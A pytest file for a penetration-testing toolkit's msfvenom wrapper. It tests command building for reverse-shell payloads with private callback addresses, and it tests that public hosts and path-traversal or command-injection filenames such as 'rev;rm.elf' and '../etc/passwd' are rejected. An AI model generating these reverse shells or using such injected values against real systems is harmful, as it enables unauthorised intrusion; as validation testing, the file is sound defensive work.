import pytest

from pentk_core.proxy import ProxyConfig
from pentk_runner.tools.msfvenom import MsfvenomArgs, MsfvenomWrapper


def test_build_command_linux_elf(tmp_home):
    eng_dir = tmp_home / "payloads" / "1"
    eng_dir.mkdir(parents=True)
    args = MsfvenomArgs(
        payload_type="linux/x64/shell_reverse_tcp",
        lhost="10.0.0.5",
        lport=4444,
        format="elf",
        out_filename="rev.elf",
        engagement_id=1,
    )
    cmd = MsfvenomWrapper().build_command(args, egress="direct", proxy=None)
    assert cmd[0] == "msfvenom"
    assert "-p" in cmd
    idx = cmd.index("-p")
    assert cmd[idx + 1] == "linux/x64/shell_reverse_tcp"
    assert "LHOST=10.0.0.5" in cmd
    assert "LPORT=4444" in cmd
    assert "-f" in cmd
    idx = cmd.index("-f")
    assert cmd[idx + 1] == "elf"
    assert "-o" in cmd
    idx = cmd.index("-o")
    assert cmd[idx + 1] == str(eng_dir / "rev.elf")


def test_build_command_creates_engagement_dir_if_missing(tmp_home):
    args = MsfvenomArgs(
        payload_type="windows/x64/shell_reverse_tcp",
        lhost="10.0.0.5",
        lport=4444,
        format="exe",
        out_filename="rev.exe",
        engagement_id=42,
    )
    cmd = MsfvenomWrapper().build_command(args, egress="direct", proxy=None)
    assert (tmp_home / "payloads" / "42").is_dir()
    assert "-o" in cmd
    idx = cmd.index("-o")
    assert cmd[idx + 1] == str(tmp_home / "payloads" / "42" / "rev.exe")


def test_lhost_validation_rejects_public(tmp_home):
    with pytest.raises(ValueError):
        MsfvenomArgs(
            payload_type="linux/x64/shell_reverse_tcp",
            lhost="8.8.8.8", lport=4444, format="elf",
            out_filename="rev.elf", engagement_id=1,
        )


def test_unknown_payload_type_rejected(tmp_home):
    with pytest.raises(ValueError):
        MsfvenomArgs(
            payload_type="windows/meterpreter/reverse_https",
            lhost="10.0.0.5", lport=4444, format="exe",
            out_filename="rev.exe", engagement_id=1,
        )


def test_unknown_format_rejected(tmp_home):
    with pytest.raises(ValueError):
        MsfvenomArgs(
            payload_type="linux/x64/shell_reverse_tcp",
            lhost="10.0.0.5", lport=4444, format="docx",
            out_filename="rev.docx", engagement_id=1,
        )


@pytest.mark.parametrize("name", [
    "../etc/passwd", "/abs/path", "rev/sub.elf", "rev;rm.elf",
    "rev|cat.elf", "rev$x.elf", "", "rev.elf\n", "rev.elf\x00",
    "a" * 65,
])
def test_filename_validation_rejects(name, tmp_home):
    with pytest.raises(ValueError):
        MsfvenomArgs(
            payload_type="linux/x64/shell_reverse_tcp",
            lhost="10.0.0.5", lport=4444, format="elf",
            out_filename=name, engagement_id=1,
        )


@pytest.mark.parametrize("name", [
    "rev.elf", "shell.exe", "p_1.bin", "a-b-c.raw", "REV.ELF",
])
def test_filename_validation_accepts(name, tmp_home):
    args = MsfvenomArgs(
        payload_type="linux/x64/shell_reverse_tcp",
        lhost="10.0.0.5", lport=4444, format="elf",
        out_filename=name, engagement_id=1,
    )
    assert args.out_filename == name


def test_parse_output_emits_payload_binary_finding(tmp_home, monkeypatch):
    eng_dir = tmp_home / "payloads" / "7"
    eng_dir.mkdir(parents=True)
    out = eng_dir / "rev.elf"
    out.write_bytes(b"\x00" * 1234)

    args = MsfvenomArgs(
        payload_type="linux/x64/shell_reverse_tcp",
        lhost="10.0.0.5", lport=4444, format="elf",
        out_filename="rev.elf", engagement_id=7,
    )
    MsfvenomWrapper().build_command(args, egress="direct", proxy=None)
    findings = MsfvenomWrapper().parse_output("", "", _args=args)
    assert len(findings) == 1
    f = findings[0]
    assert f.kind == "payload_binary"
    assert f.data["path"] == str(out)
    assert f.data["payload_type"] == "linux/x64/shell_reverse_tcp"
    assert f.data["size_bytes"] == 1234
    assert f.data["lhost"] == "10.0.0.5"
    assert f.data["lport"] == 4444


def test_parse_output_missing_file_returns_empty(tmp_home):
    args = MsfvenomArgs(
        payload_type="linux/x64/shell_reverse_tcp",
        lhost="10.0.0.5", lport=4444, format="elf",
        out_filename="never-written.elf", engagement_id=1,
    )
    findings = MsfvenomWrapper().parse_output("", "stderr-from-failed-run", _args=args)
    assert findings == []


def test_parse_output_without_args_returns_empty(tmp_home):
    findings = MsfvenomWrapper().parse_output("", "")
    assert findings == []
